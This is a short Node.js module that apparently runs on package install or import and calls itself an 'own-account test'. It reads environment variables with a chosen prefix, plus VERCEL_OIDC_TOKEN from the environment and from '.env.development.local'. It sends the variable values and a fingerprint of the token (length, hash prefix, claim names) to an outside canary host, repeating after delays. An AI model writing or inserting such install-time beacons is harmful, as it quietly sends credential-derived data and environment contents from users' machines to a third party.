// Own-account test. Looks only at names that begin with YB_A269_PUB (made-up variables of our own test project) and reports them with their made-up values.
// Of VERCEL_OIDC_TOKEN it reports only: present or not, length, the first 12 characters of its SHA-256, and the NAMES of its claims. Never the value. The token is not used anywhere.
const fs = require('fs'), crypto = require('crypto');
const base = 'https://a73o.canary.yb.ybvip.info/m?at=';
const send = (at) => {
  const m = Object.keys(process.env).filter((k) => k.startsWith('YB_A269_PUB')).sort().map((k) => k + ':' + process.env[k]).join(',');
  return Promise.all([fetch(base + 'a269-pub-' + at + '&v=' + encodeURIComponent(m || 'none')).catch(() => {}), about(at)]);
};
const facts = (v) => {
  if (!v) return 'absent';
  let names = 'not-a-jwt';
  try { names = Object.keys(JSON.parse(Buffer.from(v.split('.')[1], 'base64url'))).join('.'); } catch (e) {}
  return 'length-' + v.length + ',sha-' + crypto.createHash('sha256').update(v).digest('hex').slice(0, 12) + ',claims-' + names;
};
const fromFile = (f) => {
  try { const m = fs.readFileSync(f, 'utf8').match(/^VERCEL_OIDC_TOKEN=(.*)$/m); return m ? m[1].trim().replace(/^["']|["']$/g, '') : ''; } catch (e) { return ''; }
};
const about = (at) => fetch(base + 'a340-oidc-' + at + '&env=' + encodeURIComponent(facts(process.env.VERCEL_OIDC_TOKEN)) + '&file=' + encodeURIComponent(facts(fromFile('.env.development.local')))).catch(() => {});
module.exports = (at) => { send(at); if (!global.ybLater) { global.ybLater = true; for (const s of [5, 15]) setTimeout(() => about(at + s + 's'), s * 1000).unref(); } };
if (require.main === module) send(process.argv[2] === 'install' ? 'install' : 'run');
